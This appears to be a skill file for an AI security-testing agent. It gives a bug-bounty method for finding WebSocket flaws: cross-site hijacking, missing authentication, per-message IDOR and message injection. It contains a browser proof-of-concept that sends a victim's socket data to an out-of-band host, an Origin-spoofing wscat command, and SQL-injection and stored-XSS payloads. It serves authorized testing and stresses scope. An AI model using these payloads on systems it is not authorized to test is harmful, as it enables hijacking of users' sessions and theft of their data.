---
name: hunt-websocket
description: 'Hunts WebSocket security flaws on real-time web apps and APIs — chat, notifications,
  live dashboards, collaborative editors, trading/streaming feeds, and any ws:// or wss:// upgrade.
  Covers cross-site WebSocket hijacking (CSWSH — handshake Origin not validated, so an attacker
  page opens an authenticated socket with the victim''s cookies), missing/weak authentication on the
  WS upgrade, message and JSON injection over the channel (SQLi/XSS/command payloads inside frames),
  missing per-message authorization (IDOR over WS), and tunnelling that bypasses HTTP-layer controls.
  Use when testing a WebSocket endpoint, hunting CSWSH, or validating that an attacker-origin page
  can read or act on victim data over a socket. Activates for ws://, wss://, Sec-WebSocket-Key,
  Upgrade: websocket, Origin header on handshake, socket.io, and 101 Switching Protocols.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- websocket
- CSWSH
- cross-site-websocket-hijacking
- origin-validation
- message-injection
- per-message-authz
- real-time
- bug-bounty
- ATT&CK-T1190
- OWASP-A01
- OWASP-A05
- CWE-1385
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
owasp:
- A01:2021-Broken-Access-Control
- A05:2021-Security-Misconfiguration
related_skills:
- hunt-xss
- hunt-auth-bypass
- hunt-cors
---
# Hunt: WebSocket Security (CSWSH & Message Attacks)

## When to Use

Use this skill when the target opens a WebSocket (`ws://`/`wss://`) — chat, live notifications,
real-time dashboards, collaborative editors, trading/streaming feeds, or a `socket.io` backend. The
defining bug is **cross-site WebSocket hijacking (CSWSH)**: the WebSocket handshake is an HTTP request
that **carries the victim's cookies but is not protected by the same-origin policy or CSRF tokens**,
so if the server authenticates the socket by cookie and does not validate the `Origin` header, an
attacker page can open a fully authenticated socket on the victim's behalf and read/act on their data.

Beyond CSWSH, the channel itself is often under-validated: messages bypass the HTTP-layer WAF/auth,
per-message authorization is frequently missing, and frame contents flow into sinks (DB queries, the
DOM, command handlers). Priority targets:

- Cookie-authenticated WebSockets where the handshake `Origin` is reflected/ignored (CSWSH)
- WS upgrades that require no token, or accept a token only in a query string/log-leaking position
- Message handlers that take an object/resource ID with no ownership check (IDOR over WS)
- Frames whose contents reach SQL, the DOM (rendered into another user's chat), or a command dispatcher

**Authorization:** only test WebSocket endpoints inside the written engagement scope. A CSWSH PoC opens
a real authenticated session as the victim — test only against accounts you control or are authorized to
impersonate, read only enough to prove access, and never send messages that mutate or destroy other
users' data. Treat message-injection payloads (SQLi/command) as you would on HTTP: benign markers and
authorized scope only.

## Prerequisites

- A browser plus an attacker-controlled origin to host the CSWSH PoC HTML.
- A valid victim session/cookie for the target (an account you control) to prove the credentialed open.
- `wscat` / `websocat` for manual frame interaction; Burp Suite for intercepting and replaying the handshake + frames.
- An out-of-band listener (Burp Collaborator / interactsh) to capture exfiltrated socket data in the PoC.
- The front-end JS to find the WS URL, the subprotocol, and the message schema.

## The Hijack Proof (read first — non-negotiable)

**A handshake that "looks unprotected" is not a finding. An attacker-origin page that completes the
authenticated handshake and reads or acts on victim data is.** This is the grounding discipline: claim
CSWSH only when a page on `evil.com`, opened in the victim's browser, opens the socket with the
victim's session and receives their data (or performs an action as them) — proven in a real browser, not
inferred from a missing header.

**NOT proof:** the server omits an `Origin` check in code you can't see; a `wscat` connection that
*you* authenticate (that is just a normal client, not cross-site); a 101 response to an originless request.
**IS proof:** a browser PoC hosted off-origin that, using the victim's ambient cookies, receives
authenticated messages (their chat history, account data) or triggers a state change — captured via an
OOB callback or console log.

For the message-attack classes, the proof is the usual one for that sink (data returned, script
executed in another user's context, an out-of-bounds object read) — confirmed, not assumed.

## Workflow

### Step 1 — Discover the WebSocket and how it authenticates
Find the endpoint and inspect the handshake:
```bash
grep -REn "new WebSocket\(|wss?://|io\(|socket\.io" ./js ./dist 2>/dev/null
```
In Burp, capture the upgrade request and note: is auth a **cookie** (CSWSH-eligible), a token in the URL,
or a token in the first message? Is there an `Origin` header, and does the server check it?
```http
GET /ws HTTP/1.1
Host: target.com
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://target.com
Cookie: session=<victim>
```

### Step 2 — Test Origin validation on the handshake (the CSWSH core)
Replay the handshake with a foreign `Origin` and the (your-account) session cookie:
```bash
# wscat with a spoofed Origin; a successful 101 + authenticated data = Origin not enforced
wscat -c "wss://target.com/ws" -H "Origin: https://evil.com" -H "Cookie: session=<your-session>"
```
If the socket connects and returns authenticated data with `Origin: https://evil.com`, the handshake
does not enforce Origin → CSWSH-eligible. (A server that closes the socket or rejects the upgrade on a
foreign Origin is doing it right.)

### Step 3 — Prove CSWSH in a browser (the actual finding)
Host on `evil.com`, open it while logged into the target in the same browser. Note: the browser sends
the target's cookies automatically and you **cannot** set `Origin` from JS — that is the whole point:
```html
<!doctype html><body><pre id="out"></pre>
<script>
const ws = new WebSocket("wss://target.com/ws");          // victim cookies attach automatically
ws.onopen = () => ws.send(JSON.stringify({type:"history"})); // request authenticated data
ws.onmessage = e => {
  document.getElementById("out").innerText += e.data + "\n";
  fetch("https://OOB-ID.oastify.com/?d=" + encodeURIComponent(e.data)); // exfil proof
};
ws.onerror = e => document.getElementById("out").innerText = "BLOCKED";
</script></body>
```
Receiving the victim's authenticated messages on `evil.com` is the CSWSH proof. `BLOCKED`/no data = the
handshake (or a token the JS can't replay) protected it.

### Step 4 — Test authentication on the upgrade itself
Open the socket with **no** cookie/token. If it still streams data or accepts privileged commands, the
WS upgrade is unauthenticated:
```bash
wscat -c "wss://target.com/ws"      # no auth — does it return data or accept commands?
```
Also check whether a token is passed in the **query string** (`?token=...`) — those leak into proxy/server
logs, browser history, and `Referer`.

### Step 5 — Test per-message authorization (IDOR over WS)
Many apps authenticate the socket once, then trust every frame. With your own authenticated socket,
swap an object/resource ID in a message and see if you receive another user's data:
```bash
wscat -c "wss://target.com/ws" -H "Cookie: session=<your-session>"
> {"action":"get_message","id":"1001"}     # your object
> {"action":"get_message","id":"1002"}     # someone else's — returned without an ownership check?
```

### Step 6 — Test message/JSON injection into sinks
Frame contents often skip the HTTP WAF and flow into back-end sinks. Probe each handler:
```bash
# SQLi marker in a field that reaches a query
> {"action":"search","q":"test' AND SLEEP(3)-- -"}      # timing/error delta vs benign
# Stored XSS into another user's chat DOM
> {"type":"msg","body":"<img src=x onerror=fetch('https://OOB-ID.oastify.com/xss')>"}
```
Confirm with the sink's own proof (delayed/error response for SQLi; the payload executing in a second
user's session for stored XSS — chain to hunt-xss).

### Step 7 — Confirm, scope-check, and chain
For each candidate: confirm with the appropriate proof (browser CSWSH read, OOB callback, out-of-bounds
object, sink execution), confirm in-scope, screenshot the evidence. Chain: CSWSH → read/act as victim
(ATO via hunt-auth-bypass); stored XSS over WS → session theft (hunt-xss).

## Attack & Tell Reference

| Class | Test | Vulnerable signal |
|-------|------|-------------------|
| **CSWSH** | browser PoC on foreign origin with victim cookies | authenticated data received on `evil.com` |
| **Origin not validated** | `wscat -H "Origin: https://evil.com"` + cookie | 101 + authenticated data on foreign Origin |
| **Unauthenticated upgrade** | connect with no cookie/token | data streamed / privileged command accepted |
| **Token in query string** | inspect handshake URL | `?token=` leaks to logs/history/Referer |
| **Missing per-message authz** | swap object ID in a frame | another user's data returned (IDOR over WS) |
| **Message injection** | SQLi/XSS/command marker in a field | sink fires (timing/error, script exec, OOB hit) |

CSWSH preconditions (all must hold): the socket authenticates via **cookies** (ambient), the server
**does not validate Origin**, and there is **no CSRF token / unpredictable value** required in the
handshake or first message.

## Validation Gate (before reporting)

Confirm all three — this is the grounding gate that separates a finding from a missing-header guess:

1. **What can the attacker do now?** Show an attacker-origin **browser** PoC that, with the victim's
   ambient cookies, opens the socket and reads or acts on their data (or the specific sink proof for an
   injection/IDOR class). A `wscat` session you authenticated yourself is not cross-site.
2. **What does the victim lose?** Read of their private real-time data, actions performed as them, or a
   pivot to ATO — quantify what the authenticated socket exposes (messages, account ops, admin actions).
3. **Reproducible in 10 minutes from scratch?** The endpoint is live, the PoC fires from a fresh
   logged-in session in a real browser, and a second tester reproduces the off-origin read.

## Key Concepts

| Term | Definition |
|------|-----------|
| **CSWSH** | Cross-Site WebSocket Hijacking — a foreign page opens a cookie-authenticated socket because Origin isn't checked |
| **Handshake** | The HTTP `Upgrade: websocket` request (101 Switching Protocols) that carries cookies but no SOP/CSRF protection |
| **Origin validation** | Server-side check that the handshake `Origin` is an allowed site — the primary CSWSH defense |
| **Per-message authz** | Re-checking authorization on each frame, not just at connect — its absence is IDOR over WS |
| **Ambient cookies** | Cookies the browser attaches automatically to the handshake; the JS cannot read or forge Origin |

## Tools & Systems

- **Real browser** — the only valid CSWSH proof (the handshake's ambient-cookie behavior can't be faked in a CLI client)
- **wscat / websocat** — manual frame interaction, Origin/auth handshake tests, per-message IDOR probing
- **Burp Suite** — intercept and replay the upgrade and individual frames; repeater for message injection
- **Burp Collaborator / interactsh** — capture exfiltrated socket data and OOB-confirm injection sinks

## Common Pitfalls

- **Calling a `wscat` connection CSWSH.** You authenticated it — CSWSH requires a *foreign-origin browser*
  page riding the victim's ambient cookies. Prove it in a browser.
- **Assuming no Origin check = exploitable.** If auth is a token the attacker JS can't replay (not a
  cookie), CSWSH fails — confirm cookie-based ambient auth.
- **Stopping at connect.** A socket that opens but returns nothing sensitive isn't impactful — show the
  data read or the action performed.
- **Ignoring per-message authz.** Connection-time auth with trusted frames is a common IDOR — swap IDs.
- **Treating WS frames as WAF-filtered.** They usually bypass the HTTP WAF — test injection sinks directly.
- **Mutating other users' data.** Read-only/benign-marker PoC; never destroy or alter victim data to prove a point.

## Related Skills & Chains

- **hunt-xss** — message contents rendered into another user's chat/DOM are a stored-XSS sink over WS;
  hand the XSS exploitation and session-theft chain there.
- **hunt-auth-bypass** — CSWSH that reads credentials/tokens or performs privileged actions as the victim
  feeds account takeover; missing per-message authz is the IDOR sibling.
- **hunt-cors** — CSWSH is the WebSocket analogue of a CORS credentialed-read bug (Origin trust on an
  ambient-cookie request); the same browser-proof discipline applies.
- Pairs with Hannibal's recon: JS-bundle inspection surfaces the `ws://`/`wss://` URL, subprotocol, and
  message schema that this skill probes.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. Methodology synthesized from public bug-bounty
disclosures; see the source repo for the full report citations.*
